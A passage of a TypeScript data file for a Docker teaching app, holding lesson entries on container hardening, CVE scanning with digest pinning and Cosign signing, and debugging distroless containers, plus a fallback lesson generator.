      { icon: '💀', title: 'docker.sock = Root', desc: 'Mounting `docker.sock` gives full host control — use a filtered `docker-socket-proxy` for monitoring tools like Traefik/Portainer.' },
      { icon: '🔒', title: 'no-new-privileges', desc: 'Prevents exploiting `setuid` binaries like `sudo` or `su` inside the container.' }
    ],
    teachingTakeaway: 'Run stateless services with `read_only: true`, `noexec` `/tmp` `tmpfs`, and `no-new-privileges:true` — and treat `/var/run/docker.sock` as equivalent to root.'
  },

  'trivy-scout-supply-chain': {
    title: 'CVE Scanning (Trivy / Scout), SHA-256 Digests & Cosign Signing 🔍',
    emoji: '🔍',
    tagline: 'Why `FROM node:latest` is a ticking supply-chain bomb, and how CI gates block Critical CVEs.',
    storyScenario: 'Using `FROM node:latest` in a Dockerfile means your build today and your build tomorrow could pull completely different OS libraries — or even a compromised tag! Pin base images by immutable **SHA-256 digest** (`node:22-slim@sha256:...`), scan every built image in CI with **Trivy** or **Docker Scout** (failing PRs on `CRITICAL`/`HIGH` fixable CVEs), and sign production images with **Cosign** so Kubernetes only admits verified images!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ MUTABLE TAGS + ZERO VULNERABILITY SCANNING:
FROM node:latest # Floating tag! Unreproducible & vulnerable to tag hijacking!
# Never scanned -> ships OpenSSL Critical CVE to production!`,
      description: 'Floating `:latest` tags break reproducibility, and unscanned base images ship known high-severity CVEs straight to production.'
    },
    theSolution: {
      codeSnippet: `# ✅ DIGEST-PINNED BASE + TRIVY CI GATE + COSIGN:
FROM node:22.12-bookworm-slim@sha256:4a1b...

# In CI (GitHub Actions):
# trivy image --exit-code 1 --severity CRITICAL,HIGH --ignore-unfixed my-api:1.0
# cosign sign ghcr.io/edxpro/api@sha256:...`,
      description: 'Pin base images by SHA-256 digest (automated with Renovate/Dependabot), gate CI with Trivy/Scout, and sign artifacts with Cosign.'
    },
    visualSteps: [
      { label: 'Pin Base @sha256:...', sublabel: 'Immutable cryptographic base image', accent: 'cyan' },
      { label: 'Trivy / Scout CI Scan', sublabel: 'Blocks CRITICAL/HIGH fixable CVEs', accent: 'rose' },
      { label: 'Generate SBOM', sublabel: 'Tracks every OS & npm/pip dependency', accent: 'purple' },
      { label: 'Cosign Signature', sublabel: 'Cluster verifies image before running', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🏷️', title: ':latest = Mystery Box', desc: 'A tag is a sticky note someone can move; a `@sha256:` digest is a tamper-proof cryptographic fingerprint.' },
      { icon: '🛫', title: 'TSA X-Ray (Trivy)', desc: 'Scans every OS package and `package-lock.json` dependency before the image boards production.' },
      { icon: '🤖', title: 'Renovate + Digest Pinning', desc: 'Renovate opens automatic PRs whenever a newer patched `@sha256:` digest is released!' },
      { icon: '✍️', title: 'Cosign Keyless Signing', desc: 'Proves the image was genuinely built by your GitHub Actions workflow, not tampered in transit.' }
    ],
    teachingTakeaway: 'Ban `:latest` in production: pin base images by `@sha256:` digest, scan with Trivy/Docker Scout in CI, and sign release images with Cosign.'
  },

  'production-debugging-nsenter': {
    title: 'Debugging Distroless & Hardened Containers (`docker debug` & `buildx debug`) 🔬',
    emoji: '🔬',
    tagline: 'Inspecting shell-less Distroless / Docker Hardened Images (`docker dhi`) & stepping through failing builds interactively.',
    storyScenario: 'You followed best practices: your production image uses Distroless or **Docker Hardened Images (`docker dhi`)** with ZERO `bash`, `curl`, or CVEs! Now a weird DNS timeout hits prod, OR a `RUN` step fails mid-build. How do you debug without bloating your prod image? (1) **`docker debug`** attaches an isolated toolbox shell (`vim`, `curl`, `htop`) without touching the image! (2) Ephemeral **`--network container:api`** sidecars (`netshoot`) inspect live packets! (3) **`docker buildx debug`** drops you interactively straight into a failing Dockerfile build layer!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ INSTALLING CURL, TCPDUMP & VIM IN PROD "JUST IN CASE":
RUN apt-get install -y curl vim tcpdump net-tools
# Adds 180MB + 45 CVEs + hacker recon tools into EVERY prod container!`,
      description: 'Baking debugging utilities into production images violates least-privilege hardening and inflates CVE counts.'
    },
    theSolution: {
      codeSnippet: `# ✅ 1. ATTACH TOOLBOX TO RUNNING DISTROLESS / DHI CONTAINER:
docker debug my-hardened-api      # Built-in vim, curl, htop without altering image!

# ✅ 2. EPHEMERAL NET/PID SIDECAR:
docker run --rm -it --network container:my-api --pid container:my-api nicolaka/netshoot

# ✅ 3. STEP INTO A FAILING DOCKERFILE BUILD LAYER:
BUILDX_EXPERIMENTAL=1 docker buildx debug --invoke /bin/sh build .`,
      description: 'Keep production images minimal (Distroless / `docker dhi`) and use `docker debug`, ephemeral namespace sidecars, or `buildx debug` on demand.'
    },
    visualSteps: [
      { label: 'Hardened / Distroless Base', sublabel: 'docker dhi / distroless -> near-zero CVEs', accent: 'cyan' },
      { label: 'docker debug / Sidecar', sublabel: 'Attaches vim/curl/htop without image edits', accent: 'purple' },
      { label: 'docker buildx debug', sublabel: 'Interactive shell on failing build steps', accent: 'amber' },
      { label: 'Detach Cleanly', sublabel: 'Zero debug bloat left in production', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🩺', title: 'Doctor’s Stethoscope (`docker debug`)', desc: 'Brings `vim`, `curl`, and `htop` into a shell-less container temporarily without permanently modifying it.' },
      { icon: '🛡️', title: 'Docker Hardened Images (`docker dhi`)', desc: 'Minimal, continuously patched enterprise base images with near-zero CVEs.' },
      { icon: '🐛', title: 'buildx debug Breakpoints', desc: 'Drops you straight into the failed `RUN` layer filesystem so you don’t have to guess why `npm build` broke!' },
      { icon: '🔌', title: '--network container:api', desc: 'Lets `netshoot` (`tcpdump`, `dig`, `ss`) sniff your Distroless container’s exact `eth0`!' }
    ],
    teachingTakeaway: 'Keep production images minimal (Distroless or `docker dhi`) and debug on demand with `docker debug`, `--network container:<id>` sidecars, and `docker buildx debug`.'
  }
};

export function getStoryForTopic(topicId: string, title: string, analogy: string): VisualStory {
  if (visualStories[topicId]) {
    return visualStories[topicId];
  }

  return {
    title: `${title} 🐳`,
    emoji: '🐳',
    tagline: `Mastering container internals, OCI images, and production hardening for ${title}.`,
    storyScenario: analogy || `Imagine shipping microservices to thousands of production nodes. ${title} is the container engineering practice that keeps builds fast, images tiny, and clusters secure.`,
    theProblemWithoutIt: {
      codeSnippet: `# ❌ ANTI-PATTERN WITHOUT ${title.toUpperCase()}:
FROM node:latest
COPY . .
RUN npm install`,
      description: `Without ${title}, containers suffer from bloated images, busted build caches, root-privilege risks, or unpredictable startup failures.`
    },
    theSolution: {
      codeSnippet: `# ✅ PRODUCTION DOCKER PATTERN FOR ${title.toUpperCase()}:
# Multi-stage builds, non-root USER, healthchecks & resource limits`,
      description: `Applying ${title} delivers deterministic OCI builds, rapid CI pipelines, and hardened least-privilege runtime isolation.`
    },
    visualSteps: [
      { label: 'Build & Layer Cache', sublabel: 'Order steps from static to dynamic', accent: 'cyan' },
      { label: 'Slim Runtime Stage', sublabel: 'Distroless / slim with zero dev tools', accent: 'purple' },
      { label: 'Kernel Isolation', sublabel: 'Namespaces + cgroups + cap-drop ALL', accent: 'amber' },
      { label: 'Observable & Resilient', sublabel: 'SIGTERM handling + HEALTHCHECK', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🏢', title: 'Apartment Isolation', desc: 'Shared kernel foundation, isolated suites.' },
      { icon: '🥞', title: 'OverlayFS Layers', desc: 'Shared immutable base sheets with thin writable top.' },
      { icon: '🥷', title: 'Distroless Ninja', desc: 'Ship only the compiled runtime artifact.' },
      { icon: '🛡️', title: 'Least Privilege', desc: 'Non-root user + read-only rootfs.' }
    ],
    teachingTakeaway: `Master ${title} to run fast, reproducible, and secure OCI containers in production.`
  };
}
